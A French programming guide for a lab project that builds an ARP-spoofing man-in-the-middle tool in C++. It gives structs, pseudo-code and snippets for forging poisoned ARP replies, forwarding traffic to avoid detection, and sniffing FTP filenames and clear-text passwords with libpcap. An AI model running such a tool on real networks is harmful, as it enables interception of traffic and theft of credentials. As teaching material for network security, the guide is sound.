# INQUISITOR — Guide Pédagogique Complet

## Vue d'ensemble du projet

```
[FTP Client]  <---ARP poison---  [NOUS]  ---ARP poison--->  [FTP Server]
     |                              |                              |
     |--------trafic FTP----------->|<--------trafic FTP----------|
                              (on sniffe + forward)
```

On se place **au milieu**. On ment aux deux victimes : "l'autre, c'est moi".
Le trafic passe par nous, on lit les fichiers échangés en temps réel.

---

## Récap des includes nécessaires

```cpp
#include <iostream>
#include <string>
#include <sstream>
#include <fstream>
#include <atomic>
#include <thread>
#include <chrono>
#include <cstring>
#include <csignal>

// Réseau
#include <sys/socket.h>
#include <sys/ioctl.h>
#include <net/ethernet.h>
#include <net/if.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <ifaddrs.h>
#include <linux/if_packet.h>
#include <linux/if_ether.h>

// libpcap
#include <pcap.h>
```

**Compilation :**
```bash
c++ -std=c++23 -Wall -Wextra -o inquisitor *.cpp -lpcap
```

---

## EXERCICE 1 — Parsing & Validation des arguments

### 1.1 — Valider le format IPv4

**Prototype :**
```cpp
bool isValidIPv4(const std::string& ip) -> bool
```

**Pseudo-code :**
```
FONCTION isValidIPv4(ip):
    séparer ip par '.'
    SI nombre de parties != 4 -> retourner false
    TANT QUE partie disponible:
        SI partie vide OU non numérique -> retourner false
        SI valeur < 0 OU > 255          -> retourner false
    retourner true
```

> Utilise `std::istringstream` + `std::getline` pour splitter. Pas de `for` → `while`.

---

### 1.2 — Valider le format MAC

**Prototype :**
```cpp
bool isValidMAC(const std::string& mac) -> bool
```

**Pseudo-code :**
```
FONCTION isValidMAC(mac):
    séparer mac par ':'
    SI nombre de parties != 6 -> retourner false
    TANT QUE partie disponible:
        SI longueur != 2                -> retourner false
        SI caractères non hexadécimaux  -> retourner false
    retourner true
```

> Utilise `std::isxdigit` pour vérifier chaque caractère.

---

### 1.3 — Structure de configuration

```cpp
struct Config {
    std::string ip_src;       // IP de la victime 1 (ex: FTP client)
    std::string mac_src;      // MAC de la victime 1
    std::string ip_target;    // IP de la victime 2 (ex: FTP server)
    std::string mac_target;   // MAC de la victime 2
    bool        verbose;      // mode -v (bonus)
};
```

**Prototype :**
```cpp
Config parseArgs(int argc, char** argv) -> Config
```

**Pseudo-code :**
```
FONCTION parseArgs(argc, argv):
    SI argc < 5 -> afficher usage, quitter
    config.ip_src     = argv[1]
    config.mac_src    = argv[2]
    config.ip_target  = argv[3]
    config.mac_target = argv[4]
    config.verbose    = false
    SI argc >= 6 ET argv[5] == "-v" -> config.verbose = true
    SI !isValidIPv4(ip_src) OU !isValidIPv4(ip_target) -> erreur
    SI !isValidMAC(mac_src) OU !isValidMAC(mac_target) -> erreur
    retourner config
```

---

## EXERCICE 2 — Construire un paquet ARP

### 2.1 — Comprendre la structure d'un paquet ARP

Un paquet ARP voyage dans une **trame Ethernet**. Structure en mémoire (packed) :

```
[ En-tête Ethernet (14 bytes) ][ En-tête ARP (28 bytes) ]
```

**En-tête Ethernet :**

| Champ    | Taille  | Valeur pour ARP   |
|----------|---------|-------------------|
| dst MAC  | 6 bytes | MAC destinataire   |
| src MAC  | 6 bytes | Notre MAC          |
| EtherType| 2 bytes | `0x0806` (ARP)    |

**En-tête ARP :**

| Champ            | Taille  | Valeur                        |
|------------------|---------|-------------------------------|
| htype            | 2 bytes | `0x0001` (Ethernet)           |
| ptype            | 2 bytes | `0x0800` (IPv4)               |
| hlen             | 1 byte  | `6`                           |
| plen             | 1 byte  | `4`                           |
| oper             | 2 bytes | `0x0002` (reply)              |
| SHA (sender MAC) | 6 bytes | Notre MAC                     |
| SPA (sender IP)  | 4 bytes | IP qu'on usurpe ← LE MENSONGE |
| THA (target MAC) | 6 bytes | MAC victime                   |
| TPA (target IP)  | 4 bytes | IP victime                    |

---

### 2.2 — Structure C++ du paquet ARP

```cpp
#pragma pack(push, 1)   // CRITIQUE : interdit le padding du compilateur

struct EthernetHeader {
    uint8_t  dst[6];
    uint8_t  src[6];
    uint16_t type;      // big-endian -> htons(0x0806)
};

struct ARPHeader {
    uint16_t htype;     // htons(1)
    uint16_t ptype;     // htons(0x0800)
    uint8_t  hlen;      // 6
    uint8_t  plen;      // 4
    uint16_t oper;      // htons(2) = reply
    uint8_t  sha[6];    // sender hardware address
    uint8_t  spa[4];    // sender protocol address
    uint8_t  tha[6];    // target hardware address
    uint8_t  tpa[4];    // target protocol address
};

struct ARPPacket {
    EthernetHeader eth;
    ARPHeader      arp;
};

#pragma pack(pop)
```

> `#pragma pack(1)` est **critique**. Sans ça, le compilateur ajoute du padding
> entre les champs et le paquet est malformé — le réseau ne le comprendra pas.

---

### 2.3 — Convertir une string MAC en bytes

**Prototype :**
```cpp
void macToBytes(const std::string& mac, uint8_t out[6]) -> void
```

**Pseudo-code :**
```
FONCTION macToBytes(mac, out):
    i = 0
    séparer mac par ':'
    TANT QUE partie disponible ET i < 6:
        out[i] = std::stoi(partie, nullptr, 16)
        i++
```

**Exemple d'utilisation :**
```cpp
uint8_t mac[6];
macToBytes("aa:bb:cc:dd:ee:ff", mac);
// Résultat : mac = {0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff}
```

---

### 2.4 — Convertir une string IP en bytes

**Prototype :**
```cpp
void ipToBytes(const std::string& ip, uint8_t out[4]) -> void
```

**Pseudo-code :**
```
FONCTION ipToBytes(ip, out):
    i = 0
    séparer ip par '.'
    TANT QUE partie disponible ET i < 4:
        out[i] = static_cast<uint8_t>(std::stoi(partie))
        i++
```

**Exemple d'utilisation :**
```cpp
uint8_t ip[4];
ipToBytes("192.168.1.1", ip);
// Résultat : ip = {192, 168, 1, 1}
```

---

### 2.5 — Construire le paquet ARP Reply (poison)

C'est **le cœur du projet**. On forge un ARP reply qui ment :

> "Je suis `spoofed_ip` et mon MAC c'est `our_mac`"

**Prototype :**
```cpp
ARPPacket buildARPReply(
    const std::string& our_mac,      // notre MAC (l'attaquant)
    const std::string& spoofed_ip,   // IP qu'on usurpe
    const std::string& target_mac,   // MAC de la victime
    const std::string& target_ip     // IP de la victime
) -> ARPPacket
```

**Pseudo-code :**
```
FONCTION buildARPReply(our_mac, spoofed_ip, target_mac, target_ip):
    packet = ARPPacket{}

    // Ethernet header
    macToBytes(target_mac, packet.eth.dst)    // vers la victime
    macToBytes(our_mac,    packet.eth.src)    // depuis nous
    packet.eth.type = htons(0x0806)

    // ARP header
    packet.arp.htype = htons(1)
    packet.arp.ptype = htons(0x0800)
    packet.arp.hlen  = 6
    packet.arp.plen  = 4
    packet.arp.oper  = htons(2)               // REPLY

    macToBytes(our_mac,    packet.arp.sha)    // "mon MAC = our_mac"
    ipToBytes(spoofed_ip,  packet.arp.spa)    // "mon IP = spoofed_ip" <- MENSONGE
    macToBytes(target_mac, packet.arp.tha)
    ipToBytes(target_ip,   packet.arp.tpa)

    retourner packet
```

---

## EXERCICE 3 — Raw Socket et envoi de paquets

### 3.1 — Trouver l'interface réseau

On a besoin du **nom de l'interface** (ex: `eth0`) pour créer le socket.

**Prototype :**
```cpp
std::string getInterface() -> std::string
```

**Pseudo-code :**
```
FONCTION getInterface():
    appeler getifaddrs(&ifaddr)
    ifa = ifaddr
    TANT QUE ifa != nullptr:
        SI ifa->ifa_addr->sa_family == AF_PACKET
        ET ifa->ifa_name != "lo":
            nom = ifa->ifa_name
            freeifaddrs(ifaddr)
            retourner nom
        ifa = ifa->ifa_next
    erreur: aucune interface trouvée
```

---

### 3.2 — Récupérer notre propre MAC

**Prototype :**
```cpp
std::string getOurMAC(const std::string& iface) -> std::string
```

**Pseudo-code :**
```
FONCTION getOurMAC(iface):
    sock = socket(AF_INET, SOCK_DGRAM, 0)
    ifr.ifr_name = iface
    ioctl(sock, SIOCGIFHWADDR, &ifr)
    bytes = ifr.ifr_hwaddr.sa_data   // 6 bytes du MAC
    formater en "xx:xx:xx:xx:xx:xx"
    retourner string résultante
```

---

### 3.3 — Créer le raw socket

**Prototype :**
```cpp
int createRawSocket(const std::string& iface) -> int
```

```cpp
// Création du socket raw
int sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
if (sock < 0) -> erreur

// Bind sur l'interface spécifique
struct sockaddr_ll addr{};
addr.sll_family   = AF_PACKET;
addr.sll_protocol = htons(ETH_P_ALL);
addr.sll_ifindex  = if_nametoindex(iface.c_str());
bind(sock, (struct sockaddr*)&addr, sizeof(addr));
```

---

### 3.4 — Envoyer un paquet ARP

**Prototype :**
```cpp
void sendARPPacket(int sock, const std::string& iface, const ARPPacket& packet) -> void
```

**Pseudo-code :**
```
FONCTION sendARPPacket(sock, iface, packet):
    addr = sockaddr_ll{}
    addr.sll_ifindex = if_nametoindex(iface)
    addr.sll_halen   = 6
    copier packet.eth.dst dans addr.sll_addr   // MAC destination
    sendto(sock, &packet, sizeof(packet), 0, &addr, sizeof(addr))
```

---

## EXERCICE 4 — ARP Poisoning Full Duplex

### 4.1 — Comprendre le "full duplex"

Il faut empoisonner **les deux victimes simultanément** :

```
Paquet 1 → envoyé à ip_src :
  "Hey ip_src ! ip_target est à OUR_MAC"  (mensonge)

Paquet 2 → envoyé à ip_target :
  "Hey ip_target ! ip_src est à OUR_MAC"  (mensonge)
```

Les deux victimes pensent que l'autre c'est nous → tout le trafic passe par nous.

---

### 4.2 — Activer l'IP Forwarding

**CRITIQUE** : sans ça, les paquets reçus sont **jetés** par le kernel Linux.
La connexion FTP des victimes serait coupée net — l'attaque serait détectable.

**Prototype :**
```cpp
void enableIPForwarding() -> void
void disableIPForwarding() -> void
```

**Pseudo-code :**
```
FONCTION enableIPForwarding():
    ouvrir "/proc/sys/net/ipv4/ip_forward" en écriture
    écrire "1"
    fermer

FONCTION disableIPForwarding():
    ouvrir "/proc/sys/net/ipv4/ip_forward" en écriture
    écrire "0"
    fermer
```

---

### 4.3 — Boucle d'empoisonnement (thread dédié)

**Prototype :**
```cpp
void poisonLoop(
    int sock,
    const std::string& iface,
    const Config& cfg,
    std::atomic<bool>& running
) -> void
```

**Pseudo-code :**
```
FONCTION poisonLoop(sock, iface, cfg, running):
    our_mac = getOurMAC(iface)

    // Construire les 2 paquets d'empoisonnement
    pkt1 = buildARPReply(our_mac, cfg.ip_target, cfg.mac_src,    cfg.ip_src)
    pkt2 = buildARPReply(our_mac, cfg.ip_src,    cfg.mac_target, cfg.ip_target)

    TANT QUE running == true:
        sendARPPacket(sock, iface, pkt1)    // empoisonner src
        sendARPPacket(sock, iface, pkt2)    // empoisonner target
        std::this_thread::sleep_for(std::chrono::seconds(1))
```

> `std::atomic<bool> running` : variable partagée entre le thread poison
> et le handler SIGINT. Thread-safe sans mutex.

---

## EXERCICE 5 — Signal SIGINT et restauration ARP

### 5.1 — Capturer CTRL+C

```cpp
std::atomic<bool> g_running{true};  // variable globale

void signalHandler(int /*signal*/) -> void
```

```cpp
void signalHandler(int /*signal*/) {
    g_running = false;
}

// Dans main() :
signal(SIGINT, signalHandler);
```

---

### 5.2 — Restaurer les tables ARP

On envoie des ARP replies **vrais** pour corriger les tables empoisonnées :

```
Restaurer src    : "Hey ip_src ! ip_target est à mac_target"  (la vérité)
Restaurer target : "Hey ip_target ! ip_src est à mac_src"     (la vérité)
```

**Prototype :**
```cpp
void restoreARP(int sock, const std::string& iface, const Config& cfg) -> void
```

**Pseudo-code :**
```
FONCTION restoreARP(sock, iface, cfg):
    // On envoie depuis le MAC réel de chaque victime (pas le nôtre)
    pkt1 = buildARPReply(cfg.mac_target, cfg.ip_target, cfg.mac_src,    cfg.ip_src)
    pkt2 = buildARPReply(cfg.mac_src,    cfg.ip_src,    cfg.mac_target, cfg.ip_target)

    i = 0
    TANT QUE i < 5:   // envoyer plusieurs fois pour être sûr
        sendARPPacket(sock, iface, pkt1)
        sendARPPacket(sock, iface, pkt2)
        i++
```

---

## EXERCICE 6 — Sniffing FTP avec libpcap

### 6.1 — Ouvrir un handle pcap

**Prototype :**
```cpp
pcap_t* openPcap(const std::string& iface) -> pcap_t*
```

**Pseudo-code :**
```
FONCTION openPcap(iface):
    handle = pcap_open_live(iface, 65535, 1, 1000, errbuf)
    SI handle == nullptr -> afficher errbuf, quitter
    retourner handle
```

> Paramètres de `pcap_open_live` :
> - `snaplen = 65535` : capture le paquet entier
> - `promisc = 1` : mode promiscuous (capture tout le trafic, même pas pour nous)
> - `timeout_ms = 1000` : délai de flush du buffer

---

### 6.2 — Appliquer un filtre BPF

On ne veut capturer que le port 21 (commandes FTP) :

**Prototype :**
```cpp
void applyFilter(pcap_t* handle, const std::string& filter) -> void
```

**Pseudo-code :**
```
FONCTION applyFilter(handle, filter):
    struct bpf_program fp
    pcap_compile(handle, &fp, filter.c_str(), 0, PCAP_NETMASK_UNKNOWN)
    pcap_setfilter(handle, &fp)
    pcap_freecode(&fp)
```

**Utilisation :**
```cpp
applyFilter(handle, "tcp port 21");
```

---

### 6.3 — Calculer les offsets dans un paquet capturé

Pour accéder au payload FTP, il faut sauter les headers :

```
[ Ethernet (14 bytes fixe) ][ IP (variable) ][ TCP (variable) ][ PAYLOAD FTP ]
```

```cpp
// Calculer la longueur du header IP (champ IHL, bits 0-3, * 4)
const uint8_t* ip_header  = packet + 14;
int            ip_hlen    = (ip_header[0] & 0x0F) * 4;

// Calculer la longueur du header TCP (champ Data Offset, bits 12-15, * 4)
const uint8_t* tcp_header = ip_header + ip_hlen;
int            tcp_hlen   = ((tcp_header[12] >> 4) & 0xF) * 4;

// Offset final du payload
int payload_offset = 14 + ip_hlen + tcp_hlen;
int payload_len    = header->caplen - payload_offset;
```

---

### 6.4 — Callback de traitement des paquets

**Prototype :**
```cpp
void packetHandler(
    u_char*                    user,    // données utilisateur castées en Config*
    const struct pcap_pkthdr*  header,  // métadonnées (longueur, timestamp)
    const u_char*              packet   // données brutes du paquet
) -> void
```

**Pseudo-code :**
```
FONCTION packetHandler(user, header, packet):
    cfg = reinterpret_cast<Config*>(user)

    ip_header      = packet + 14
    ip_hlen        = (ip_header[0] & 0x0F) * 4
    tcp_header     = ip_header + ip_hlen
    tcp_hlen       = ((tcp_header[12] >> 4) & 0xF) * 4
    payload_offset = 14 + ip_hlen + tcp_hlen
    payload_len    = header->caplen - payload_offset

    SI payload_len <= 0 -> retourner

    payload = std::string(packet + payload_offset, payload_len)
    parseFTP(payload, cfg->verbose)
```

**Lancement de la boucle de capture :**
```cpp
pcap_loop(handle, 0, packetHandler, reinterpret_cast<u_char*>(&cfg));
// 0 = boucle infinie jusqu'à pcap_breakloop()
```

---

## EXERCICE 7 — Parser FTP

### 7.1 — Commandes FTP à surveiller

| Commande            | Direction          | Signification                |
|---------------------|--------------------|------------------------------|
| `RETR <filename>`   | client → serveur   | **téléchargement** d'un fichier |
| `STOR <filename>`   | client → serveur   | **upload** d'un fichier      |
| `USER <login>`      | client → serveur   | login (bonus -v)             |
| `PASS <password>`   | client → serveur   | mot de passe (bonus -v)      |

---

### 7.2 — Extraire la valeur après une commande FTP

**Prototype :**
```cpp
std::string extractFTPValue(const std::string& payload, const std::string& cmd) -> std::string
```

**Pseudo-code :**
```
FONCTION extractFTPValue(payload, cmd):
    SI payload ne commence pas par cmd -> retourner ""
    valeur = payload depuis position cmd.size()
    trouver '\r' ou '\n' dans valeur
    retourner valeur tronquée avant ce caractère
```

---

### 7.3 — Parser et afficher

**Prototype :**
```cpp
void parseFTP(const std::string& payload, bool verbose) -> void
```

**Pseudo-code :**
```
FONCTION parseFTP(payload, verbose):
    SI payload commence par "RETR ":
        filename = extractFTPValue(payload, "RETR ")
        afficher "[FTP] GET: " + filename

    SINON SI payload commence par "STOR ":
        filename = extractFTPValue(payload, "STOR ")
        afficher "[FTP] PUT: " + filename

    SINON SI verbose ET payload commence par "USER ":
        afficher "[FTP] USER: " + extractFTPValue(payload, "USER ")

    SINON SI verbose ET payload commence par "PASS ":
        afficher "[FTP] PASS: " + extractFTPValue(payload, "PASS ")

    SINON SI verbose:
        afficher "[FTP] " + payload    // tout le trafic FTP brut
```

> Utilise `std::string::starts_with` (C++20/23) :
> ```cpp
> if (payload.starts_with("RETR ")) { ... }
> ```

---

## EXERCICE 8 — Intégration dans le `main`

**Structure générale du programme :**

```
1.  parseArgs(argc, argv)          → Config cfg
2.  getInterface()                 → std::string iface
3.  getOurMAC(iface)               → std::string our_mac
4.  createRawSocket(iface)         → int sock
5.  enableIPForwarding()
6.  signal(SIGINT, signalHandler)  → g_running = false sur CTRL+C
7.  std::thread t1(poisonLoop, sock, iface, cfg, std::ref(g_running))
8.  openPcap(iface)                → pcap_t* handle
9.  applyFilter(handle, "tcp port 21")
10. pcap_loop(handle, 0, packetHandler, reinterpret_cast<u_char*>(&cfg))
      (bloque jusqu'à pcap_breakloop ou erreur)
11. t1.join()
12. restoreARP(sock, iface, cfg)
13. disableIPForwarding()
14. close(sock)
15. pcap_close(handle)
```

> **Astuce** : dans le `signalHandler`, appeler `pcap_breakloop(handle)` pour
> débloquer `pcap_loop` proprement (nécessite que `handle` soit accessible,
> donc globale ou via un wrapper).

---

## EXERCICE 9 (BONUS) — Mode Verbose `-v`

Déjà intégré dans `parseFTP` via `cfg.verbose`. Il suffit de :

1. Détecter `-v` dans `parseArgs` → `cfg.verbose = true`
2. Passer `&cfg` au callback via `pcap_loop(..., reinterpret_cast<u_char*>(&cfg))`
3. Dans `packetHandler`, caster `user` en `Config*` pour lire `verbose`

**Ce que le mode verbose doit afficher :**
- Toutes les commandes FTP (USER, PASS, TYPE, CWD, LIST, QUIT, etc.)
- Toutes les réponses du serveur (220, 331, 230, 250, etc.)
- Credentials en clair (LOGIN + MOT DE PASSE interceptés)
